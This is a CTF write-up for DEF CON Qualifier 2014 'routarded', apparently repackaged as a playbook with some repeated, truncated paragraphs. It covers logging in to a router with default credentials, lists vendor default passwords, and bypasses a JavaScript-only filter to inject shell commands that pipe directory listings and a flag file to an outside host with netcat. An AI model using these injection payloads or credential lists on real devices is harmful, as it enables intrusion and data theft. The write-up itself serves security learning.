# DEF CON CTF Qualifier 2014: routarded

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4C54072F4199E517`
> Repository: ctfs/write-ups-2014
> Original path: def-con-ctf-qualifier-2014/routarded/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/def-con-ctf-qualifier-2014/routarded/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Def Con CTF Qualifier 2014
**Difficulty:** 

## Description

The hint mentioned default credentials, so we tried some default credentials. After some trying, we found out leaving the username field empty and entering admin for the password successfully logged us in. In the router’s web interface, there was a page to ping IP addresses and domain names (amongst other things). When we attempted to add another command to that, the command was sanitized. For example, entering {target_ip}; ls got sanitized into {target_ip}. However, we saw the sanitizing happening in the browser. Seems like a case of JavaScript-only protection! We disabled JavaScript in our browser and tried entering ; ls. This effectively bypassed the filter (i.e. they didn’t do any sanitizing on

## Concept

The hint mentioned default credentials, so we tried some default credentials. After some trying, we found out leaving the username field empty and entering admin for the password successfully logged us in. In the router’s web interface, there was a page to ping IP addresses and domain names (amongst other things). When we attempted to add another command to that, the command was sanitized. For example, entering {target_ip}; ls got sanitized into {target_ip}. However, we saw the sanitizing happening in the browser. Seems like a case of JavaScript-only protection! We disabled JavaScript in our browser and tried entering ; ls. This effectively bypassed the filter (i.e. they didn’t do any sanitizing on

## Objective

Reproduce the documented solution for DEF CON CTF Qualifier 2014: routarded and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Casing the joint
- Casing the joint (command 2)
- Casing the joint (command 3)

## Tools

curl, netcat, file

## Phases

### analysis: Write-up

The hint mentioned default credentials, so we tried some default credentials. After some trying, we found out leaving the username field empty and entering admin for the password successfully logged us in. In the router’s web interface, there was a page to ping IP addresses and domain names (amongst other things). When we attempted to add another command to that, the command was sanitized. For example, entering {target_ip}; ls got sanitized into {target_ip}. However, we saw the sanitizing happening in t

Documented artifact:
bower_components
flag
requirements.txt
routarded.py
static
templates

**Expected:** The flag is: l0l, can't believe they still do this shit

### analysis: Casing the joint

Connecting to the server via browser greated you with a standard HTTP auth prompt. There was no splash page, and I don’t recall anything fancy in the headers, so no hints there… Defaults, okay, but WHICH defaults? I started with your basics by hand (you never know!) admin:admin, admin:password, admin:blank, administrator:administrator, etc. all without success, I didn't have a password list for router defaults on hand but about 2 minutes of Goog-fu turned some up. I found http://defaultpassword.

```bash
cat passwords.txt | awk '{print $6" "$7}' > first_pass.txt
cat first_pass.txt | awk {gsub('\\(none\\)','',$1); gsub('\\(none\\)','',$2);print $1" "$2}' > second_pass.txt
cat second_pass.txt | awk {gsub('n\\a','',$1); gsub('n\\a','',$2);print $1" "$2}' > third_pass.txt
cat third_pass.txt | awk {gsub('\\(blank\\)','',$1); gsub('\\(blank\\)','',$2);print $1" "$2}' > last_pass.txt
```

**Expected:** admin admin
admin administrator
admin password

### analysis: Casing the joint (command 2)

Connecting to the server via browser greated you with a standard HTTP auth prompt. There was no splash page, and I don’t recall anything fancy in the headers, so no hints there… Defaults, okay, but WHICH defaults? I started with your basics by hand (you never know!) admin:admin, admin:password, admin:blank, administrator:administrator, etc. all without success, I didn't have a password list for router defaults on hand but about 2 minutes of Goog-fu turned some up. I found http://defaultpassword.

Documented artifact:
3com    cellplex        7000    Telnet  admin   admin   Admin   No
3COM    CellPlex        7000    Telnet  tech    tech    Admin   No
3COM    CellPlex                HTTP    admin   synnet  Admin   No
3COM    CoreBuilder     7000/6000/3500/2500     Telnet  debug   synnet          No
3COM    CoreBuilder     7000/6000/3500/2500     Telnet  tech    tech            No
3COM    HiPerARC        v4.1.x  Telnet  adm     (none)  Admin   No

**Expected:** admin admin
admin administrator
admin password

### analysis: Casing the joint (command 3)

Connecting to the server via browser greated you with a standard HTTP auth prompt. There was no splash page, and I don’t recall anything fancy in the headers, so no hints there… Defaults, okay, but WHICH defaults? I started with your basics by hand (you never know!) admin:admin, admin:password, admin:blank, administrator:administrator, etc. all without success, I didn't have a password list for router defaults on hand but about 2 minutes of Goog-fu turned some up. I found http://defaultpassword.

Documented artifact:
admin admin
tech tech
admin synnet
debug synnet
tech tech
adm

**Expected:** admin admin
admin administrator
admin password

### analysis: Now we're in, let's look around

There really wasn't much to see, under the "tools" or "settings" tab (I can't remember which) there were two tools that caught my eye, one was a traceroute, the other ping. Running either returned nothing. I actually thought something was misconfigured (like legitmately, not in the "break this piece" sense) and looked around for a few more minutes before deciding to see if I could abuse the ping tool. I was going in blind though since I couldn't tell if these tools were even getting to a system

Documented artifact:
ping [ google.com ]
(page hangs for roughly 3 seconds, loads)
ping [ 127.asdf.asdf.174188 ]
(page loads immediately)

**Expected:** ping [ 127.0.0.1; nc myvps.domains.lol 4545; ]
...
Connection from {target_ip}:49245

### analysis: Now we're in, let's look around (command 2)

There really wasn't much to see, under the "tools" or "settings" tab (I can't remember which) there were two tools that caught my eye, one was a traceroute, the other ping. Running either returned nothing. I actually thought something was misconfigured (like legitmately, not in the "break this piece" sense) and looked around for a few more minutes before deciding to see if I could abuse the ping tool. I was going in blind though since I couldn't tell if these tools were even getting to a system

```bash
nc -vvv -lp 4545
Listening on any address 4545 (worldscores)
```

**Expected:** ping [ 127.0.0.1; nc myvps.domains.lol 4545; ]
...
Connection from {target_ip}:49245

### analysis: Scope the joint

Well we confirmed we had an injectable script, and we confirmed we could phone home, now we just need to get our hands on that flag... but where the hell is it and where the hell am I?! On my listening machine...

Documented artifact:
..snip..
/home/routarded/ (or / I don't remember...)
-rw-r--r--  1 routarded routarded  21   May 14 19:56 flag
..snip..

**Expected:** ping [ 127.0.0.1; ls -lahR /home/ | nc myvps.domains.lol 4545; ]

### analysis: Gettin’ the goods

Well, we've found it, so we’re pretty much done, all I need to do now is read the file and we’re golden. And on my listening machine...

```bash
nc -vvv -lp 4545
Listening on any address 4545 (worldscores)
Connection from {target_ip}:49245
The flag is: l0l, can't believe they still do this shit
```

**Expected:** ping [ 127.0.0.1; cat /home/routarded/flag | nc myvps.domains.lol 4545; ]

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `def-con-ctf-qualifier-2014/routarded/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/def-con-ctf-qualifier-2014/routarded/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
